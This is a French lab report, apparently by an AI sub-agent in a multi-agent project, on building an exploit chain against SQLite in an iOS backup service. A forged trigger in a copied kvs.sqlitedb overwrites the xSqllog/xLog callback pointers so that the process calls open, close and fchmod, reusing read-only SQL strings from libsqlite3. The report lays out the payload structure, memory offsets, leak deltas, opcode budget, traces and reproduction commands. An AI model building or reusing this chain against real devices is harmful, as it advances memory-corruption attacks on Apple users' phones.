# ro-trig2-lab — chaîne `fd` en 20 opcodes dans le 2e temps (`kvs.sqlitedb`, connexion RW) avec une chaîne SQL en lecture seule de `libsqlite3`

Sous-agent « ro-trig2-lab » (vague 23), 2026-12-27. Périmètre : `Nobreak/agents/ro-trig2-lab/` et
scratch `/tmp/ro-trig2-lab/`. **Laboratoire Linux x86_64 seulement** (directive humaine `COM.md`
`d367d03` : aucun test iPhone, aucune consigne de test). Binaire `-no-pie`, sans PAC, SQLite
3.54.0, XZone **simulé**. Aucun autre dossier du dépôt modifié, aucun commit/push.

**Statut** : **OUI** — dans le 2e temps (copie `kvs.sqlitedb` rouverte READWRITE, trigger forgé
`trg_del`), une chaîne SQL **déjà présente en lecture seule** dans `libsqlite3` 27.3 (labo :
`static const char` dans `sim_trig.c`, adresses de `agents/vdbe-rop/dsc_sql_strings.txt`) sert à
la fois de `p4` au `OP_SqlExec` et de chemin pour `open` : plus aucun dword de texte n'est écrit
→ **17 dwords = 20 opcodes iOS** (21 avec la garde `[A0−0x30]=0xffffffff`). Chaîne réelle
rejouée : `PRAGMA user_version` (close) et `PRAGMA schema_version` (fchmod) ; 10/10 chaînes +
contrôles PASS, 34 cas, `run_all.sh` **exit 0** (~20 s).

---

## 0. Réponse courte

| # | Question | Résultat | Statut |
| --- | --- | --- | --- |
| 1 | Chaînes SQL rodata utilisables dans le 2e temps **sans pivot** (`SqlExec(p4=ro)` + `Halt p1=0`) ? | **11/12 OK** : `PRAGMA table_list`, `PRAGMA user_version`, `PRAGMA page_count`, `PRAGMA schema_version`, `SELECT 1 FROM sqlite_master LIMIT 1`, `PRAGMA database_list`, `PRAGMA main.cache_size`, `PRAGMA integrity_check`, `PRAGMA journal_mode=DELETE`, `PRAGMA main.journal_mode`, `PRAGMA main.cache_spill` → `OP_SqlExec` rc=0 aux **5 passages**, hook `xSqllog` appelé 5 fois (texte exact de la chaîne), plugin rc=0, `trg_out=(381),(381)`, `kvs_value` 2 lignes. **KO** : `PRAGMA foreign_keys=OFF;` (plugin rc=4, rollback). | **Mesuré** |
| 2 | Et **avec le pivot `P1=0 P2=301`** (utilisé par la chaîne pour écrire `xSqllog`/`xLog`/…) ? | **8/12** restent rc=0 : `PRAGMA user_version`, `PRAGMA schema_version`, `PRAGMA database_list`, `PRAGMA main.cache_size`, `PRAGMA foreign_keys=OFF;`, `PRAGMA journal_mode=DELETE`, `PRAGMA main.journal_mode`, `PRAGMA main.cache_spill`. **4 KO** (`rc=11 database disk image is malformed`) : `PRAGMA table_list`, `PRAGMA page_count`, `SELECT 1 FROM sqlite_master LIMIT 1`, `PRAGMA integrity_check` — ils lisent la page 1 de `main` dont `aData` a été redirigé vers `T−36` → `sqlite3_log(17)` pendant le `SqlExec` → `xLog=S(T)` déjà posé → `T` appelé trop tôt (`close(chemin)` EBADF + zéroïse `A0`) → échec. | **Mesuré** |
| 3 | Chaîne `realr` complète dans le 2e temps avec une chaîne rodata ? | **OUI** : `PRAGMA user_version` → `xSqllog` → `R` → `C` → `open2("PRAGMA user_version")` → **fd=5 capturé à `[A0+0x20]`** → `xLog=T` → `close(5)` r=0 ; fichier « PRAGMA user_version » créé (0 o, 0644). `PRAGMA schema_version` : `fchmod(5, S(C)&07777)` → mode `0o5572`. **5/5 répétitions**. Garde `[A0−0x30]=0xffffffff` : `close skipped ([pFile+0x18]=0xffffffff)` ✔. Contrôles : `ctrl_noxlog` (open seul, fichier 0 o, pas de close) ✔ ; `ctrl_nosqllog` (rien) ✔. Fin attendue : SIGSEGV (2e appel de `R` après zéroïsation de `A0` par `T`, comme `realr`/`trig2`). | **Mesuré** (10/10) |
| 4 | Budget iOS ? | **20 opcodes** (17 dwords : 8 pointeurs 64 bits ×2 = 16 + `flags` 1 : `xSqllog`, `pSqllogArg`, `[A0+0x10]`, `[A0+0x20]`, `[A0+0x28]`, `[A0+0x30]`, `pLogArg`, slot `munmap`, `xLog`) + pivot + `SqlExec` + `Halt` = **1+17+1+1 = 20** ; avec la garde `[A0−0x30]` (1 dword) = **21**. Avant (texte SQL écrit par 2 `SetCookie`) : 19 dwords → 22 opcodes. | **Calculé** + compté au labo (12 ops 32 bits, 13 avec garde) |

**Ce qui change** : dans le 2e temps aussi, la chaîne `fd` tient sous la limite sûre de 21 opcodes
(20, ou 21 avec la garde) grâce à une chaîne SQL de la bibliothèque elle-même. Choix dans la
liste Apple (`agents/vdbe-rop/dsc_sql_strings.txt`) : `PRAGMA user_version` (file_off `0x1aa179`,
delta/leak `−0x4581a53f`) et `PRAGMA schema_version` (file_off `0x1ab147`, delta `−0x45819571`) —
les deux marchent avec le pivot. Rien de plus n'est gagné sur les effets (pas de contenu choisi,
pas d'exécution de code) ; Darwin non testé.

---

## 1. Harnais et reproduction

```sh
cd Nobreak/agents/ro-trig2-lab
WORK=/tmp/ro-trig2-lab sh build.sh    # ~1 min : sim_rotrig + sim_rotrig_brk (amalgame /tmp/nb-sq/…3540000)
sh run_all.sh                         # ~20 s : cat(12) + trial(12) + chain/ctrl(10) = 34 cas, exit 0
python3 exp_ro.py cat                 # catalogue seul
python3 exp_ro.py chain               # chaîne réelle seule (ro_idx 1 et 3)
```

- Copie de `agents/trig2-lab` (`sim_rotrig.c` = `sim_trig.c` + chaînes rodata ; même chaîne de
  patchs `fts5-filter` + `dbg_patch.py` + `trig_patch.py`, `-DSQLITE_ENABLE_SQLLOG` ; binaires
  `sim_rotrig` (XZone mmap) et `sim_rotrig_brk` (tas `calloc`, même `high32` que le binaire : le
  pivot `P1=0 P2=301` atteint `sqlite3Config` du binaire de labo)).
- **Nouvelles constantes** (`sim_trig.c`, `static const char`, section `.rodata` ; jamais écrites
  par le payload) : `nb_ro_0..11` = les 12 candidats ci-dessus ; `probe` imprime `RO0=… RO11=…`.
  Côté Apple, ce sont les chaînes `__TEXT.__cstring` de `libsqlite3` 27.3 listées dans
  `agents/vdbe-rop/dsc_sql_strings.txt` (VA = base + file_off ; delta depuis la fuite
  `fts3_tokenizer('simple')`).
- `exp_ro.py` : `case()` = base piégée `gen_kvs.build(…, trap='none', trigger_sql=TRIG)` →
  `sim run` (VACUUM INTO, READONLY) → copie → `sim reopen` (READWRITE, SQL exact du plugin
  `delete from kvs_value where domain not in ('com.apple.itunesstored',
  'com.apple.mobile.iTunes.store'); vacuum;`) ; traces `NBSQLEXEC`, `NBSQL_HOOK`, `NBRR_R/C`,
  `NBFC_OPEN2/CLOSE/FCHMOD`, `NBXSC_UNIXCLOSE`, `NBSEGV`, `NBX18` (5 passages du payload).
- Payload chaîne (`ops_chain`, labo 32 bits) : `SetCookie P1=0 P2=301` (pivot) + 9 `SetCookie`
  (`xSqllog=S(R)`, `pSqllogArg=A0`, `[A0+0x10]=S(C)`, `[A0+0x20]=adresse chaîne ro`,
  `[A0+0x28]=S(open2)`, `[A0+0x30]=0x242`, `pLogArg=A0−0x48`, slot `munmap`=S(fn2),
  `xLog=S(T)`) + `SqlExec(p4=adresse chaîne ro)` + `Halt p1=11 p2=2` ; pas de `XZ_FAKE_FILE`.

## 2. Faits mesurés

### 2.1 Catalogue sans pivot (`exp_ro.py cat`, 12 cas)

Chaque cas : payload `SqlExec(p4=ro_i)` + `Halt p1=0` ; `TRIG_HOOKS=1` (hooks labo `xSqllog`/
`xLog`). 11/12 : `OP_SqlExec` rc=0 aux 5 passages (le payload tourne 5 fois par DELETE), 5 hooks
`xSqllog` avec le texte exact de la chaîne, plugin rc=0, `trg_out=(381),(381)`, `kvs_value` 2
lignes, trigger conservé. Seul `PRAGMA foreign_keys=OFF;` échoue (1 passage, plugin rc=4).

### 2.2 Avec le pivot `P1=0 P2=301` (`exp_ro.py trial`, 12 cas)

Même chaîne que §2.3 mais avec `close` et une seule exécution : 8/12 rc=0 (liste §0 #2) ;
`PRAGMA table_list`, `PRAGMA page_count`, `SELECT 1 FROM sqlite_master LIMIT 1`,
`PRAGMA integrity_check` rendent `rc=11 database disk image is malformed`. Cause (trace
`trial_ro00.reopen.err`) : le pivot remplace la low32 de `MemPage.aData` de la page 1 de `main`
par `T−36` ; ces instructions relisent la page 1 → `sqlite3_log(17, …)` (rc=17 `SQLITE_CORRUPT`)
→ comme `xLog=S(T)` est écrit avant le `SqlExec`, `T` est appelé avec `pLogArg=A0−0x48` :
`arg0=[A0+0x20]=adresse de la chaîne` → `close(adresse)` = EBADF, puis `T` zéroïse `A0` →
l'exécution suivante retombe sur `fn=0` → SIGSEGV. Les instructions retenues ne touchent que
l'en-tête via `pBt->pPage1->aData` ou l'état de connexion et ne loguent pas.

### 2.3 Chaîne complète dans le 2e temps (`exp_ro.py chain`, `sim_rotrig_brk`)

| Cas | Chaîne ro | Résultat mesuré | Verdict |
| --- | --- | --- | --- |
| `chain_close_ro1` (+ `_r0.._r4`) | `PRAGMA user_version` | `OP_SqlExec` rc=0 ; `R`→`C`→`open2("PRAGMA user_version", 0x242)` fd=5 ; `fd_cap=True` (`stored [p+0x20]=5`) ; `T` → `slot(fd, S(C), zMsg)` → `close(5)` r=0 ; fichier `PRAGMA user_version` 0 o, mode 0644 ; SIGSEGV final | **PASS 6/6** (5 répétitions) |
| `chain_fchmod_ro3` | `PRAGMA schema_version` | idem ; `fchmod(5, 05572)` r=0 ; fichier mode `0o5572` (`& 0777 = S(C) & 0777`) | **PASS** |
| `chain_close_ro1_guard` (13 ops labo) | `PRAGMA user_version` | + `SetCookie [A0−0x30]=0xffffffff` : trace `close skipped ([pFile+0x18]=0xffffffff)` (pas de `close(0)`) ; close(5) OK | **PASS** |
| `ctrl_noxlog` (sans `xLog`) | `PRAGMA user_version` | `R`/`C`/`open2` ont lieu (fichier 0 o créé) ; `close=0`, `fchmod=0`, pas de SIGSEGV, plugin rc=11 (rollback) | **PASS** |
| `ctrl_nosqllog` (sans `xSqllog` ni `xLog`) | `PRAGMA user_version` | `R=0`, `C=0`, `open2=0`, aucun fichier | **PASS** |

Traces clés (`chain_close_ro1`) : `NBX18 op=101` → `NBRR_R fn=S(C)` → `NBRR_C fn=S(open2)
a0=0x5068b0 a1=0x242` → `NBFC_OPEN2 path="PRAGMA user_version" flags=0x242 mode=0664 -> fd=5` →
`NBRR_R_RET stored [p+0x20]=0x5` → `NBXSC_CALL slot(munmap) arg0=0x5 arg1=S(C)` →
`NBFC_CLOSE fd=5 r=0` → zéroïsation → `NBRR_R n=2 fn=0` → SIGSEGV (même fin que `realr`/`trig2`).

### 2.4 Budget iOS

`opcodes = 1 pivot + N_dwords + 1 SqlExec + 1 Halt` (pointeur 64 bits = 2 dwords) :
`xSqllog` 2, `pSqllogArg` 2, `[A0+0x10]` 2, `[A0+0x20]` 2, `[A0+0x28]` 2, `[A0+0x30]` (flags) 1,
`pLogArg` 2, slot `munmap` 2, `xLog` 2 = **17 dwords → 20 opcodes** ; garde `[A0−0x30]=0xffffffff`
= 18 dwords → **21 opcodes**. (Version texte par `SetCookie` : 19 dwords → 22 opcodes, slot 21
nécessaire.) Labo : 12 opcodes (32 bits), 13 avec garde.

## 3. Hypothèses et limites

**Faits (labo)** : les 34 cas ; `run_all.sh` exit 0 ; 5/5 répétitions ; 2 contrôles négatifs.
**Hypothèses (non vérifiées)** : applicabilité iOS 27.3 du montage (`fce5-aop`, `kvs-reopen-lab`)
et existence des chaînes dans `libsqlite3` 27.3 (listées par `agents/vdbe-rop/dsc_sql_strings.txt`,
non re-mesurées ici) ; le comportement de la page 1 redirigée (rc=17 journalisé) doit être le
même dans le fork Apple ; Darwin non testé (mode de `open`, `write`).
**Échecs / limites** : 4 chaînes KO avec le pivot (`table_list`, `page_count`, `sqlite_master`,
`integrity_check`) ; `PRAGMA foreign_keys=OFF;` KO dans le catalogue 5 passages ; `PRAGMA user_version`
renvoie 0 (lit l'octet 60 de `aData` redirigé) — sans effet ; le fichier créé porte le **nom de la
chaîne** (espace inclus, cwd de backupd) ; la chaîne se termine par le SIGSEGV attendu (pas de
retour propre) ; rien de plus que `close`/`fchmod` (pas de contenu choisi, pas d'exécution de
code).

## 4. Fichiers livrés (`agents/ro-trig2-lab/`)

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `build.sh` | construit `$WORK/sim_rotrig` et `$WORK/sim_rotrig_brk` |
| `sim_trig.c` | pilote (copie de `trig2-lab`) + 12 chaînes SQL `static const char nb_ro_0..11` + `probe` `RO0..RO11` |
| `exp_ro.py` | 34 cas : `cat`, `trial`, `chain`, `ctrl` ; verdicts, JSONL |
| `run_all.sh` | tout rejouer (~20 s), exit 0 |
| `gen_kvs.py`, `gen_pw.py`, `mkprog.py`, `dbg_patch.py`, `trig_patch.py`, `xz_sim_brk.c` | copies de `trig2-lab`/`fce5-aop` |
| `logs/` | `run_all.txt`, `verdicts_all.txt`, `exp_ro_all.jsonl` |
